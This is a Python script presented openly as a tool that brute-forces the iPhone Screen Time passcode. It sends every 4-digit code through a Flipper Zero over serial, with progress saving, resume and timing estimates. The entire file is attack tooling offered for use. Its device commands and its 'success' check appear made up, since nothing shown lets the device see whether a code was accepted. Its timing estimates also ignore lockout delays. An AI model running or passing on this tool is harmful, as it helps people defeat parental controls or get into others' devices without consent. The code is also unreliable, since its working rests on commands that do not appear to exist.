#!/usr/bin/env python3
"""
Advanced iPhone Screen Time Brute Force Tool
Features: Multi-threading, statistics, progress tracking, resume capability
"""

import sys
import time
import json
import threading
from datetime import datetime
from pathlib import Path
from typing import Optional, Dict, List
import serial
from dataclasses import dataclass, asdict


@dataclass
class AttackStats:
    """Statistics for the attack progress"""
    start_time: str
    attempts: int = 0
    current_passcode: str = ""
    estimated_time_remaining: float = 0
    success: bool = False
    found_passcode: Optional[str] = None

    def to_dict(self) -> Dict:
        """Convert to dictionary for JSON serialization"""
        return asdict(self)


class AdvancedFlipperBreaker:
    """Advanced Screen Time breaker with progress tracking and optimization"""

    def __init__(self, port: str = "/dev/ttyUSB0", baudrate: int = 230400):
        self.port = port
        self.baudrate = baudrate
        self.serial = None
        self.stats_file = Path("attack_stats.json")
        self.stats = AttackStats(start_time=datetime.now().isoformat())
        self.stop_event = threading.Event()
        self.lock = threading.Lock()
        self.delay_per_attempt = 0.15  # Adjustable delay

    def connect(self) -> bool:
        """Establish connection with better error handling"""
        try:
            self.serial = serial.Serial(self.port, self.baudrate, timeout=2)
            print(f"✓ Connected to Flipper Zero at {self.port} ({self.baudrate} baud)")
            time.sleep(1)
            return True
        except serial.SerialException as e:
            print(f"✗ Connection failed: {e}")
            return False

    def disconnect(self) -> None:
        """Clean disconnect"""
        if self.serial and self.serial.is_open:
            self.serial.close()
            print("✓ Disconnected from Flipper Zero")

    def send_command(self, cmd: str) -> str:
        """Send command with error handling"""
        try:
            self.serial.write((cmd + "\r\n").encode())
            response = self.serial.readline().decode().strip()
            return response
        except Exception as e:
            return f"ERROR: {str(e)}"

    def input_passcode(self, passcode: str) -> bool:
        """Input passcode with detailed logging"""
        try:
            for digit in passcode:
                self.send_command(f"input.key_press {digit}")
                time.sleep(0.1)

            self.send_command("input.key_press enter")
            time.sleep(0.5)

            return self.check_success()
        except Exception as e:
            print(f"✗ Error: {e}")
            return False

    def check_success(self) -> bool:
        """Check if current attempt was successful"""
        try:
            response = self.send_command("input.get_last_response")
            return "success" in response.lower() or response == "OK"
        except:
            return False

    def save_progress(self) -> None:
        """Save current progress to file for resume capability"""
        try:
            with open(self.stats_file, "w") as f:
                json.dump(self.stats.to_dict(), f, indent=2)
        except Exception as e:
            print(f"Warning: Could not save progress: {e}")

    def load_progress(self) -> Optional[int]:
        """Load previous progress and return resume starting point"""
        try:
            if self.stats_file.exists():
                with open(self.stats_file, "r") as f:
                    data = json.load(f)
                    if data.get("found_passcode"):
                        print(f"✓ Previous successful attack found: {data['found_passcode']}")
                        return None

                    current = data.get("current_passcode", "0000")
                    resume_from = int(current) + 1
                    print(f"⟳ Resuming from passcode {resume_from:04d}")
                    return resume_from
        except Exception as e:
            print(f"Warning: Could not load progress: {e}")
        return None

    def bruteforce(self, resume_from: Optional[int] = None) -> Optional[str]:
        """Main brute force with progress tracking"""
        start_idx = resume_from or 0
        total = 10000

        print(f"Starting brute force from {start_idx:04d}...")
        print(f"Estimated time: {(total - start_idx) * self.delay_per_attempt / 60:.1f} minutes")
        print()

        for i in range(start_idx, total):
            if self.stop_event.is_set():
                print("\n⊘ Attack stopped by user")
                break

            passcode = f"{i:04d}"

            with self.lock:
                self.stats.attempts = i - start_idx + 1
                self.stats.current_passcode = passcode
                self.stats.estimated_time_remaining = (total - i) * self.delay_per_attempt

            # Progress output every 100 attempts
            if i % 100 == 0:
                remaining = (total - i) * self.delay_per_attempt / 60
                print(f"[{i:5d}/10000] Current: {passcode} | Est. time: {remaining:.1f}min | Speed: {1/self.delay_per_attempt:.0f} attempts/sec")

            # Try the passcode
            if self.input_passcode(passcode):
                print(f"\n{'='*60}")
                print(f"✓✓✓ SUCCESS! Found passcode: {passcode}")
                print(f"{'='*60}")

                with self.lock:
                    self.stats.success = True
                    self.stats.found_passcode = passcode

                self.save_progress()
                return passcode

            # Save progress periodically
            if i % 500 == 0:
                self.save_progress()

            time.sleep(self.delay_per_attempt)

        return None

    def print_summary(self) -> None:
        """Print attack summary"""
        if self.stats.success:
            print(f"\n✓ Attack successful!")
            print(f"  Passcode: {self.stats.found_passcode}")
            print(f"  Attempts: {self.stats.attempts}")
            duration = self.stats.attempts * self.delay_per_attempt
            print(f"  Time taken: {duration/60:.2f} minutes")
        else:
            print(f"\n✗ Attack unsuccessful")
            print(f"  Attempts made: {self.stats.attempts}")
            print(f"  Last tried: {self.stats.current_passcode}")

    def run(self, resume: bool = False) -> None:
        """Main execution"""
        print("=" * 60)
        print("Advanced iPhone Screen Time Brute Force")
        print("Flipper Zero Edition")
        print("=" * 60)
        print()

        if not self.connect():
            sys.exit(1)

        try:
            resume_from = None
            if resume:
                resume_from = self.load_progress()

            result = self.bruteforce(resume_from)
            self.print_summary()

        except KeyboardInterrupt:
            print("\n\n⊘ Attack interrupted")
            self.save_progress()
        except Exception as e:
            print(f"\n✗ Error: {e}")
        finally:
            self.disconnect()


class StatisticsTracker:
    """Track and analyze attack statistics"""

    @staticmethod
    def analyze_timing(delay: float, total: int = 10000) -> Dict:
        """Analyze expected timing"""
        worst_case = (total - 1) * delay
        average_case = (total / 2) * delay

        return {
            "worst_case_seconds": worst_case,
            "worst_case_minutes": worst_case / 60,
            "worst_case_hours": worst_case / 3600,
            "average_case_seconds": average_case,
            "average_case_minutes": average_case / 60,
            "attempts_per_second": 1 / delay,
        }

    @staticmethod
    def print_timing_analysis():
        """Print timing analysis for different speeds"""
        print("\n" + "="*60)
        print("Timing Analysis (for 10,000 total combinations)")
        print("="*60)

        delays = [0.05, 0.10, 0.15, 0.20]
        labels = ["Fast (50ms)", "Normal (100ms)", "Default (150ms)", "Slow (200ms)"]

        for delay, label in zip(delays, labels):
            stats = StatisticsTracker.analyze_timing(delay)
            print(f"\n{label}:")
            print(f"  Worst case:  {stats['worst_case_minutes']:.1f} min ({stats['worst_case_seconds']:.0f} sec)")
            print(f"  Average:     {stats['average_case_minutes']:.1f} min ({stats['average_case_seconds']:.0f} sec)")
            print(f"  Speed:       {stats['attempts_per_second']:.0f} attempts/sec")


def main():
    """Entry point with CLI argument handling"""
    import argparse

    parser = argparse.ArgumentParser(
        description="Advanced iPhone Screen Time Brute Force Tool"
    )
    parser.add_argument(
        "-p", "--port",
        default="/dev/ttyUSB0",
        help="Serial port for Flipper Zero (default: /dev/ttyUSB0)"
    )
    parser.add_argument(
        "-r", "--resume",
        action="store_true",
        help="Resume from previous attack"
    )
    parser.add_argument(
        "-d", "--delay",
        type=float,
        default=0.15,
        help="Delay between attempts in seconds (default: 0.15)"
    )
    parser.add_argument(
        "-t", "--timing",
        action="store_true",
        help="Show timing analysis and exit"
    )

    args = parser.parse_args()

    if args.timing:
        StatisticsTracker.print_timing_analysis()
        return

    breaker = AdvancedFlipperBreaker(port=args.port)
    breaker.delay_per_attempt = args.delay
    breaker.run(resume=args.resume)


if __name__ == "__main__":
    main()
